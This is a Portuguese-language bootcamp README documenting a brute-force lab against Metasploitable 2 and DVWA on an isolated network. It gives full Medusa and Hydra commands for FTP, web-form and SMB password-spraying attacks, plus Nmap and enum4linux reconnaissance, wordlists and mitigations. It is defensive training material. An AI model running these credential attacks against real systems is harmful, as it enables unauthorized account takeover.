# Ataques de Força Bruta com Medusa e Kali Linux

> Projeto prático do bootcamp **Santander | Cibersegurança do Zero à Prática** (DIO).
> Simulação de ataques de força bruta em ambiente controlado na minha máquina, com foco em **auditoria de segurança**, documentação técnica e **medidas de mitigação**.

---

## Aviso Legal e Ético

Todo o conteúdo deste repositório tem **finalidade exclusivamente educacional**. 
Os testes foram executados na **minha maquina**, usando máquinas virtuais de minha propriedade e em **rede interna (host-only)**, sem qualquer conexão com a internet ou com sistemas de terceiros.

---

## 📑 Índice

- [Objetivos](#-objetivos)
- [O que é um Ataque de Força Bruta](#-o-que-é-um-ataque-de-força-bruta)
- [Ferramentas Utilizadas](#-ferramentas-utilizadas)
- [Topologia do Laboratório](#-topologia-do-laboratório)
- [1. Configuração do Ambiente](#1-configuração-do-ambiente)
- [2. Reconhecimento com Nmap](#2-reconhecimento-com-nmap)
- [3. Wordlists](#3-wordlists)
- [4. Cenário A — Força Bruta em FTP](#4-cenário-a--força-bruta-em-ftp)
- [5. Cenário B — Formulário Web (DVWA)](#5-cenário-b--formulário-web-dvwa)
- [6. Cenário C — Password Spraying em SMB](#6-cenário-c--password-spraying-em-smb)
- [7. Validação dos Acessos](#7-validação-dos-acessos)
- [8. Medidas de Mitigação](#-8-medidas-de-mitigação)
- [Estrutura do Repositório](#-estrutura-do-repositório)
- [Conclusões e Aprendizados](#-conclusões-e-aprendizados)
- [Referências](#-referências)

---

## 🎯 Objetivos

- Compreender como funcionam ataques de força bruta em diferentes serviços (**FTP, Web e SMB**).
- Utilizar o **Kali Linux** e a ferramenta **Medusa** para auditoria de senhas em ambiente controlado.
- Documentar os processos técnicos de forma clara, estruturada e reprodutível.
- Reconhecer vulnerabilidades comuns e propor **medidas de mitigação** eficazes.
- Usar o **GitHub** como portfólio técnico.

---

## 💡 O que é um Ataque de Força Bruta

Força bruta é a técnica de tentar **sistematicamente** combinações de credenciais até encontrar uma válida. As variações mais comuns são:

| Técnica | Descrição |
|---|---|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres. Lento e custoso. |
| **Ataque de dicionário** | Testa uma lista pré-definida de senhas prováveis (*wordlist*). |
| **Credential stuffing** | Reutiliza pares usuário/senha vazados em outros serviços. |
| **Password spraying** | Testa **poucas senhas comuns** contra **muitos usuários**, evitando bloqueio por tentativas. |

O **Medusa** automatiza esse processo, suportando ataques **paralelos e modulares** contra diversos protocolos.

---

## 🛠 Ferramentas Utilizadas

| Ferramenta | Função |
|---|---|
| **Kali Linux** | Distribuição ofensiva — máquina atacante |
| **Metasploitable 2** | VM propositalmente vulnerável — máquina alvo |
| **DVWA** | *Damn Vulnerable Web Application* (já incluída no Metasploitable 2) |
| **VirtualBox** | Virtualização das máquinas |
| **Medusa** | Motor de força bruta paralelo e modular |
| **Nmap** | Reconhecimento e varredura de portas/serviços |

---

## 🌐 Topologia do Laboratório (Na minha máquina)

```
          ┌──────────────────── Rede Interna / Host-Only ─────────────────────┐
          │                                                                    │
   ┌───────────────┐                                              ┌────────────────────┐
   │   Kali Linux   │  ───────  Ataques (Medusa) ──────────►       │  Metasploitable 2   │
   │  (Atacante)    │                                              │  (Alvo + DVWA)      │
   │  10.0.0.10     │  ◄──────  Serviços: FTP/HTTP/SMB  ──────      │  10.0.0.20          │
   └───────────────┘                                              └────────────────────┘
```

---

## 1. Configuração do Ambiente

### 1.1. Criação da rede isolada no VirtualBox

Para garantir isolamento total, fiz com quem ambas as VMs ficam em uma rede que **não acessa a internet**:

1. No VirtualBox: `Arquivo` → `Ferramentas` → `Gerenciador de Rede`.
2. Criar uma rede **Host-Only** (`Somente Host`) ou **Rede Interna**.
3. Em cada VM: `Configurações` → `Rede` → `Conectado a:` → **Rede Interna** (ou *Host-Only*).

### 1.2. Descobrindo o IP das máquinas


# No Kali
ip addr show

# No Metasploitable 2 (login padrão: msfadmin / msfadmin)
ifconfig


### 1.3. Teste de conectividade


# A partir do Kali, confirme que o alvo responde
ping -c 4 10.0.0.20


---

## 2. Reconhecimento com Nmap

Antes de atacar, identifiquei **quais serviços** estão expostos e **quais portas** estão abertas.


# Varredura completa de portas e serviços com detecção de versão
nmap -sV -p- 10.0.0.20 -oN images/nmap_scan.txt


Saída esperada (resumo) no Metasploitable 2:


PORTA     ESTADO  SERVIÇO     VERSÃO
21/tcp    open    ftp         vsftpd 2.3.4
80/tcp    open    http        Apache httpd 2.2.8  (DVWA)
139/tcp   open    netbios-ssn Samba smbd 3.X
445/tcp   open    netbios-ssn Samba smbd 3.X


---

## 3. Wordlists

Para o laboratório em minha maquina, usei **wordlists simples** criadas manualmente, além das nativas do Kali.

### 3.1. Wordlists do projeto

wordlists/usuarios.txt

msfadmin
admin
user
root
service
postgres


wordlists/senhas.txt`

msfadmin
admin
password
123456
root
user
service
batman


---

## 4. Cenário A — Força Bruta em FTP

O serviço **FTP (porta 21)** não usa criptografia

### Sintaxe do Medusa


medusa -h 10.0.0.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp


| Parâmetro | Significado |
|---|---|
| `-h` | Host alvo (IP) |
| `-H` | Arquivo com lista de hosts |
| `-u` | Usuário único |
| `-U` | Arquivo de usuários |
| `-p` | Senha única |
| `-P` | Arquivo de senhas |
| `-M` | Módulo/serviço a atacar (`ftp`, `http`, `smbnt`...) |
| `-t` | Nº de threads (tentativas paralelas) |
| `-f` | Para no primeiro login válido encontrado |
| `-O` | Arquivo de log da saída |

### Exemplo otimizado (com threads e log)


medusa -h 10.0.0.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
       -M ftp -t 4 -f -O images/ftp_resultado.txt


### Resultado esperado


ACCOUNT FOUND: [ftp] Host: 10.0.0.20 User: msfadmin Password: msfadmin [SUCCESS]

---

## 5. Cenário B — Formulário Web (DVWA)

Aqui automatizamos tentativas em um **formulário de login HTTP** (POST) do DVWA, com o nível de segurança em **Low**.

### 5.1. Preparação

1. Acesse `http://10.0.0.20/dvwa` no navegador do Kali.
2. Login inicial do DVWA: `admin` / `password`.
3. Vá em `DVWA Security` e defina o nível como **Low**.
4. Observe a estrutura do formulário (campos `username`, `password`, `Login`) e capture o **cookie de sessão** (`PHPSESSID`) via DevTools (F12 → Application → Cookies) ou interceptando com o Burp Suite.

### 5.2. Ataque com o módulo `web-form` do Medusa


medusa -h 10.0.0.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"GET?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m FORM-COOKIE:"security=low; PHPSESSID=SEU_COOKIE_AQUI"


| Campo | Papel |
|---|---|
| `^USER^` / `^PASS^` | Marcadores substituídos pelas wordlists |
| `DENY-SIGNAL` | Texto que indica **falha** de login (ajuda a detectar sucesso por ausência) |
| `FORM-COOKIE` | Cookie de sessão necessário para a requisição ser aceita |

> 💡 A sintaxe do módulo web varia entre versões do Medusa. Em alguns casos é mais prático demonstrar este cenário com o **Hydra**, que tem um módulo `http-get-form` muito direto:
>

> hydra -L wordlists/usuarios.txt -P wordlists/senhas.txt 10.0.0.20 \
> http-get-form "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: security=low; PHPSESSID=SEU_COOKIE"


---

## 6. Cenário C — Password Spraying em SMB

No **SMB (portas 139/445)** aplicamos *password spraying*: poucas senhas contra vários usuários.

### 6.1. Enumeração de usuários


# Enumera usuários via SMB com a suíte enum4linux
enum4linux -U 10.0.0.20 | tee images/smb_usuarios.txt


### 6.2. Password spraying com Medusa


# Testa UMA senha comum contra VÁRIOS usuários (reduz risco de bloqueio)
medusa -h 10.0.0.20 -U wordlists/usuarios.txt -p "msfadmin" \
       -M smbnt -t 1 -O images/smb_resultado.txt


> O módulo `smbnt` é o indicado para autenticação SMB/NetBIOS. O `-t 1` (uma thread) e uma única senha por rodada tornam o ataque mais "discreto" e fiel ao conceito de *spraying*.

---

## 7. Validação dos Acessos

Encontrar a senha **não encerra** a auditoria — é preciso **comprovar o acesso**.


# FTP: conectar com a credencial descoberta
ftp 10.0.0.20
# > Name: msfadmin / Password: msfadmin

# SMB: listar compartilhamentos
smbclient -L //10.0.0.20 -U msfadmin

# SMB: acessar um compartilhamento
smbclient //10.0.0.20/tmp -U msfadmin


A validação transformou a "tentativa bem-sucedida" em uma **evidência concreta** de impacto essencial em um relatório de pentest.

---

## 8. Medidas de Mitigação

O objetivo final da auditoria é **corrigir**. Recomendações para cada vetor:

### Contra força bruta (geral)
**Políticas de senha forte**: mínimo de 12+ caracteres, com complexidade e proibição de senhas vazadas.
**Bloqueio de conta** (*account lockout*) após X tentativas falhas.
**Rate limiting** e **atraso progressivo** (*throttling*) entre tentativas.
**MFA / 2FA** — mesmo com a senha, o atacante não entra.
**Monitoramento e alertas** (SIEM) para picos de tentativas de login.
**Fail2Ban** para banir IPs com múltiplas falhas.

### Específicas por serviço
| Serviço | Mitigação |
|---|---|
| **FTP** | Substituir por **SFTP/FTPS** (criptografado); desabilitar login anônimo; restringir por IP. |
| **Web (DVWA)** | **CAPTCHA**, tokens anti-CSRF, lockout, WAF e logging de autenticação. |
| **SMB** | Desabilitar **SMBv1**; exigir assinatura SMB; restringir por firewall; política de lockout no AD. |

### Exemplo de Fail2Ban para FTP (vsftpd)

# /etc/fail2ban/jail.local
[vsftpd]
enabled  = true
port     = ftp,ftp-data
filter   = vsftpd
logpath  = /var/log/vsftpd.log
maxretry = 3
bantime  = 3600


---

## Estrutura do Repositório

```
.
├── README.md                 # Este documento
├── wordlists/
│   ├── usuarios.txt          # Lista de usuários do laboratório
│   └── senhas.txt            # Lista de senhas do laboratório

```

---

## Conclusões e Aprendizados

- Força bruta continua **eficaz** sempre que há **senhas fracas** e **ausência de controles** (lockout, MFA, monitoramento).
- O Medusa se destaca pelo **paralelismo** e pela **modularidade**, cobrindo múltiplos protocolos com a mesma lógica de parâmetros.
- A fase de **reconhecimento (Nmap)** é tão importante quanto o ataque: sem mapear os serviços, o ataque é cego.
- A real entrega de valor de uma auditoria está na **validação do acesso** e nas **recomendações de mitigação**, não apenas em "quebrar" a senha.
- Documentar o processo é parte essencial do trabalho de segurança — reprodutibilidade e clareza importam tanto quanto a técnica.

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação](https://github.com/jmk-foofus/medusa/wiki)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [Metasploitable 2 — Documentação](https://docs.rapid7.com/metasploit/metasploitable-2/)